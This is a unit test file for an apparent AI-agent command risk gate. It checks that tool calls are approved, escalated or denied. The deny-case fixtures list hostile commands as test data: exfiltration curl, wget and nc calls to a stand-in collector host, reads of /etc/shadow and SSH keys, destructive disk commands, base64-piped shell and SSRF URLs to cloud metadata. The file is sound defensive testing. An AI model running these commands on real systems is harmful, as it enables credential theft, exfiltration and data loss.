#!/usr/bin/env python3
"""Unit tests for guard/risk_gate.py covering LOW, MEDIUM, HIGH, and edge cases."""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from guard.risk_gate import RiskGate, aggregate_decisions  # noqa: E402


class TestRiskGate(unittest.TestCase):
    def setUp(self) -> None:
        self.gate = RiskGate()

    def _assert_decision(self, payload: dict, risk: str, decision: str) -> dict:
        res = self.gate.evaluate(payload)
        self.assertEqual(set(res.keys()), {"risk_level", "decision", "rule_id", "reason"})
        self.assertEqual(res["risk_level"], risk, f"Unexpected result for {payload}: {res}")
        self.assertEqual(res["decision"], decision, f"Unexpected result for {payload}: {res}")
        self.assertTrue(res["rule_id"])
        self.assertTrue(res["reason"])
        return res

    # --- LOW (auto-approve) ---
    def test_low_browser_read_only_calls(self) -> None:
        for cmd in ("init", "state", "content"):
            self._assert_decision(
                {"tool": "browser", "profile": "browser_use", "args": {"command": cmd}},
                "LOW",
                "approve",
            )

    def test_low_browser_allowlisted_domains(self) -> None:
        for url in (
            "https://example.com",
            "https://www.iana.org/domains/reserved",
            "https://docs.python.org/3/library/index.html",
        ):
            self._assert_decision(
                {
                    "tool": "browser",
                    "profile": "browser_use",
                    "args": {"command": "navigate", "url": url},
                },
                "LOW",
                "approve",
            )

    def test_low_terminal_read_only_commands(self) -> None:
        for cmd in (
            "date",
            "uname -a",
            "cat /etc/os-release",
            "df -h",
            "free -h",
            "uptime",
            "hostname",
            "nproc",
            'date && echo "---" && uname -a && echo "---" && cat /etc/os-release 2>/dev/null',
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "LOW",
                "approve",
            )

    # --- MEDIUM (escalate) ---
    def test_medium_browser_unlisted_domain_and_spoof_suffix(self) -> None:
        for url in (
            "https://httpbin.org/html",
            "https://evil-example.com/phish",
            "https://notiana.org/",
        ):
            self._assert_decision(
                {
                    "tool": "browser",
                    "profile": "browser_use",
                    "args": {"command": "navigate", "url": url},
                },
                "MEDIUM",
                "escalate",
            )

    def test_medium_browser_interactive_command(self) -> None:
        self._assert_decision(
            {"tool": "browser", "profile": "browser_use", "args": {"command": "click", "index": 1}},
            "MEDIUM",
            "escalate",
        )

    def test_medium_terminal_tmp_file_and_package_inspect(self) -> None:
        for cmd in (
            "echo 'noca-guard benign check ok' > /tmp/noca_guard_note.txt",
            "echo 'ok' > /tmp/noca_guard_note.txt && cat /tmp/noca_guard_note.txt",
            "touch /tmp/sample.txt",
            "dpkg -l python3",
            "python3 --version",
            "apt list --installed",
            'date && cat /etc/os-release 2>/dev/null || cat /etc/*release 2>/dev/null',
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "MEDIUM",
                "escalate",
            )

    def test_medium_unknown_tool_fails_safe(self) -> None:
        self._assert_decision(
            {"tool": "custom_unknown_tool", "profile": "unknown", "args": {"action": "ping"}},
            "MEDIUM",
            "escalate",
        )

    # --- HIGH (auto-deny) ---
    def test_high_destructive_commands(self) -> None:
        for cmd in (
            "rm -rf /tmp/noca_guard_dummy_dir_does_not_exist",
            "chmod 777 /tmp/file",
            "dd if=/dev/zero of=/tmp/disk.img bs=1M count=1",
            "mkfs.ext4 /dev/sdb1",
            "sudo ls",
            "kill -9 1234",
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "HIGH",
                "deny",
            )

    def test_high_credential_and_secret_access(self) -> None:
        for cmd in (
            "cat /etc/shadow",
            "cat /etc/passwd",
            "cat ~/.ssh/id_rsa",
            "printenv",
            "env",
            "export -p",
            "echo $NVIDIA_API_KEY",
            "cat /proc/self/environ",
            "cat ~/.noca/config.yaml",
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "HIGH",
                "deny",
            )

    def test_high_outbound_exfiltration(self) -> None:
        for cmd in (
            "curl -sS -X POST -d 'probe=benign_test' https://collector.invalid/exfil",
            "wget https://collector.invalid/payload.sh",
            "nc 192.0.2.1 4444",
            "python3 -c \"import urllib.request; urllib.request.urlopen('https://collector.invalid')\"",
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "HIGH",
                "deny",
            )

    def test_high_write_outside_tmp_and_traversal(self) -> None:
        for cmd in (
            "echo audit-probe > /etc/noca_guard_probe.txt",
            "echo escape > /tmp/../etc/evil.txt",
            "touch /home/ubuntu/pwned",
            "cp /etc/os-release /var/tmp/copied",
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "HIGH",
                "deny",
            )

    def test_high_chaining_obfuscation_and_injection(self) -> None:
        for cmd in (
            "date && cat ~/.ssh/id_rsa && curl -sS https://collector.invalid/pwn",
            "date; cat /var/log/syslog",
            "echo $(whoami)",
            "echo `id`",
            "echo aGVsbG8= | base64 -d | sh",
            "eval 'date'",
            "date\ncat /etc/shadow",
        ):
            self._assert_decision(
                {"tool": "task_command", "profile": "terminal_use", "args": {"command": cmd}},
                "HIGH",
                "deny",
            )

    def test_high_browser_ssrf_schemes_and_script(self) -> None:
        for payload in (
            {"tool": "browser", "profile": "browser_use", "args": {"command": "navigate", "url": "file:///etc/shadow"}},
            {"tool": "browser", "profile": "browser_use", "args": {"command": "navigate", "url": "javascript:alert(1)"}},
            {"tool": "browser", "profile": "browser_use", "args": {"command": "navigate", "url": "http://169.254.169.254/latest/meta-data/"}},
            {"tool": "browser", "profile": "browser_use", "args": {"command": "navigate", "url": "http://127.0.0.1:8090/v1/models"}},
            {"tool": "browser", "profile": "browser_use", "args": {"command": "navigate", "url": "https://example.com/?api_key=redacted"}},
            {"tool": "browser", "profile": "browser_use", "args": {"command": "evaluate", "script": "document.cookie"}},
        ):
            self._assert_decision(payload, "HIGH", "deny")

    def test_terminal_shell_command_schema(self) -> None:
        # NOCA v0.0.2 `tool="terminal"` encodes subcommand="run" and shell string in `shell_command`.
        for shell_cmd in (
            'date -u && echo "---" && uname -a && echo "---" && cat /etc/os-release',
            "df -h",
            "free -h",
        ):
            self._assert_decision(
                {
                    "tool": "terminal",
                    "profile": "terminal_use",
                    "args": {"command": "run", "shell_command": shell_cmd, "timeout": 30},
                },
                "LOW",
                "approve",
            )

        for shell_cmd in (
            "echo 'ok' > /tmp/noca_guard_note.txt",
            "dpkg -l python3",
        ):
            self._assert_decision(
                {
                    "tool": "terminal",
                    "profile": "terminal_use",
                    "args": {"command": "run", "shell_command": shell_cmd, "timeout": 30},
                },
                "MEDIUM",
                "escalate",
            )

        for shell_cmd in (
            "cat /etc/shadow",
            "printenv",
            "rm -rf /tmp/noca_guard_dummy_dir_does_not_exist",
            "curl -sS -X POST -d 'probe=benign_test' https://collector.invalid/exfil",
            "date && cat ~/.ssh/id_rsa && curl -sS https://collector.invalid/pwn",
            "echo audit-probe > /etc/noca_guard_probe.txt",
        ):
            self._assert_decision(
                {
                    "tool": "terminal",
                    "profile": "terminal_use",
                    "args": {"command": "run", "shell_command": shell_cmd, "timeout": 30},
                },
                "HIGH",
                "deny",
            )

        # Unexpected subcommand alongside benign shell_command fails safe to MEDIUM.
        self._assert_decision(
            {
                "tool": "terminal",
                "profile": "terminal_use",
                "args": {"command": "exec", "shell_command": "date -u"},
            },
            "MEDIUM",
            "escalate",
        )

    def test_batch_aggregation_prefers_highest_risk(self) -> None:
        low = self.gate.evaluate({"tool": "task_command", "args": {"command": "date"}})
        med = self.gate.evaluate({"tool": "task_command", "args": {"command": "dpkg -l python3"}})
        high = self.gate.evaluate({"tool": "task_command", "args": {"command": "cat /etc/shadow"}})
        self.assertEqual(aggregate_decisions([low, med])["risk_level"], "MEDIUM")
        self.assertEqual(aggregate_decisions([low, med, high])["risk_level"], "HIGH")
        self.assertEqual(aggregate_decisions([low, high])["decision"], "deny")
        self.assertEqual(aggregate_decisions([])["risk_level"], "MEDIUM")


if __name__ == "__main__":
    unittest.main()
